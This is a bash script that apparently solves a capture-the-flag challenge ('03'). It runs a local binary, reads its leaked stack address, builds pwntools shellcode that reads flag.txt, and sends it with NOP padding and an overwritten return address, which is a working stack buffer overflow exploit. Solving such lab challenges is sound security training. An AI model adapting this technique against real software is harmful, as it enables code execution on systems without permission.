#!/usr/bin/env bash
# 03 Shellcode from a Kali terminal: run the binary as a bash coprocess, read the leaked buffer address,
# build shellcode with pwntools' `shellcraft` CLI and send it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/03
checksec --file=./chall 2>&1 | grep -E 'RELRO|Stack|Canary|NX|PIE'
shellcraft -f raw amd64.linux.cat flag.txt > /tmp/sc03          # pwntools CLI: open/read/write flag.txt
shellcraft -f raw amd64.linux.exit 0 >> /tmp/sc03
echo "[*] shellcode: $(stat -c %s /tmp/sc03) bytes"
coproc P { ./chall; }
exec {IN}<&"${P[0]}" {OUT}>&"${P[1]}"        # keep the pipes even after the process exits
read -t 5 -r line <&$IN; echo "    $line"
addr=${line##* }
python3 -c "import sys,struct; sc=open('/tmp/sc03','rb').read(); sys.stdout.buffer.write(sc.ljust(136, b'\x90') + struct.pack('<Q', $addr))" >&$OUT
timeout 3 cat <&$IN | tee /tmp/o03 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o03 | head -1)"
